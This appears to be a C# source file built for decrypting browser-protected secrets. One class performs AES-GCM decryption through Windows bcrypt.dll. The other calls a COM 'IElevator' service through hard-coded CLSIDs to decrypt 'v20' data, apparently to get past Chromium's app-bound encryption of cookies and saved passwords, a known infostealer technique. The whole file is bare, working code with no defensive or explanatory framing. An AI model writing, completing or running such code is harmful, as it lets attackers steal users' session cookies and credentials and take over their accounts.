using System;
using System.Runtime.InteropServices;
using System.Runtime.InteropServices.ComTypes;
using System.Text;

public class AesGcmCng {
    [DllImport("bcrypt.dll", CharSet = CharSet.Unicode)]
    static extern uint BCryptOpenAlgorithmProvider(out IntPtr phAlgorithm, string pszAlgId, string pszImplementation, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptSetProperty(IntPtr hObject, [MarshalAs(UnmanagedType.LPWStr)] string pszProperty, byte[] pbInput, int cbInput, int dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptGenerateSymmetricKey(IntPtr hAlgorithm, out IntPtr phKey, IntPtr pbKeyObject, int cbKeyObject, byte[] pbSecret, int cbSecret, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptDecrypt(IntPtr hKey, byte[] pbInput, int cbInput, IntPtr pPaddingInfo, byte[] pbIV, int cbIV, byte[] pbOutput, int cbOutput, out int pcbResult, uint dwFlags);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptDestroyKey(IntPtr hKey);
    [DllImport("bcrypt.dll")]
    static extern uint BCryptCloseAlgorithmProvider(IntPtr hAlgorithm, uint dwFlags);

    [StructLayout(LayoutKind.Sequential)]
    struct BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO {
        public int cbSize, dwInfoVersion;
        public IntPtr pbNonce; public int cbNonce;
        public IntPtr pbAuthData; public int cbAuthData;
        public IntPtr pbTag; public int cbTag;
        public IntPtr pbMacContext; public int cbMacContext;
        public int cbAAD; public long cbData; public int dwFlags;
    }

    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ciphertext, byte[] tag) {
        IntPtr hAlg, hKey;
        if (BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0) != 0) return null;
        byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
        BCryptSetProperty(hAlg, "ChainingMode", mode, mode.Length, 0);
        if (BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0) != 0) {
            BCryptCloseAlgorithmProvider(hAlg, 0); return null;
        }
        IntPtr pNonce = Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce, 0, pNonce, nonce.Length);
        IntPtr pTag = Marshal.AllocHGlobal(tag.Length); Marshal.Copy(tag, 0, pTag, tag.Length);
        var info = new BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO {
            cbSize = Marshal.SizeOf(typeof(BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO)),
            dwInfoVersion = 1,
            pbNonce = pNonce, cbNonce = nonce.Length,
            pbTag = pTag, cbTag = tag.Length,
            cbData = ciphertext.Length
        };
        IntPtr pInfo = Marshal.AllocHGlobal(Marshal.SizeOf(info)); Marshal.StructureToPtr(info, pInfo, false);
        byte[] plain = new byte[ciphertext.Length]; int res;
        uint status = BCryptDecrypt(hKey, ciphertext, ciphertext.Length, pInfo, null, 0, plain, plain.Length, out res, 0);
        Marshal.FreeHGlobal(pNonce); Marshal.FreeHGlobal(pTag); Marshal.FreeHGlobal(pInfo);
        BCryptDestroyKey(hKey); BCryptCloseAlgorithmProvider(hAlg, 0);
        if (status != 0) return null;
        Array.Resize(ref plain, res); return plain;
    }
}public class ElevatorDecrypt {
    [ComImport, Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IElevator {
        int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.LPWStr)] string a, [MarshalAs(UnmanagedType.LPWStr)] string b, [MarshalAs(UnmanagedType.LPWStr)] string c, [MarshalAs(UnmanagedType.LPWStr)] string d, uint e, out IntPtr f);
        int EncryptData([MarshalAs(UnmanagedType.Interface)] IStream p, [MarshalAs(UnmanagedType.Interface)] out IStream c, out uint e);
        int DecryptData([MarshalAs(UnmanagedType.Interface)] IStream c, [MarshalAs(UnmanagedType.Interface)] out IStream p, out uint e);
    }
    [DllImport("ole32.dll")] static extern int CreateStreamOnHGlobal(IntPtr h, bool f, [MarshalAs(UnmanagedType.Interface)] out IStream p);
    [DllImport("ole32.dll")] static extern int CoCreateInstance(ref Guid c, IntPtr o, uint ctx, ref Guid i, [MarshalAs(UnmanagedType.IUnknown)] out object p);

    public static byte[] DecryptV20(byte[] raw) {
        Guid iid = new Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8");
        Guid[] clsids = {
            new Guid("708860E0-F641-4611-8895-7D867DD3675B"),
            new Guid("A949CB4E-C4F9-44C4-B110-04440A6423D0")
        };
        foreach (var clsid in clsids) {
            try {
                object obj; Guid curClsid = clsid;
                if (CoCreateInstance(ref curClsid, IntPtr.Zero, 4, ref iid, out obj) != 0) continue;
                IElevator elev = (IElevator)obj;
                IStream ins; CreateStreamOnHGlobal(IntPtr.Zero, true, out ins);
                ins.Write(raw, raw.Length, IntPtr.Zero); ins.Seek(0, 0, IntPtr.Zero);
                IStream outs; uint err;
                if (elev.DecryptData(ins, out outs, out err) != 0 || outs == null) continue;
                System.Runtime.InteropServices.ComTypes.STATSTG st;
                outs.Stat(out st, 1);
                byte[] buf = new byte[st.cbSize]; IntPtr r = IntPtr.Zero;
                outs.Read(buf, buf.Length, r); return buf;
            } catch { continue; }
        }
        return null;
    }
}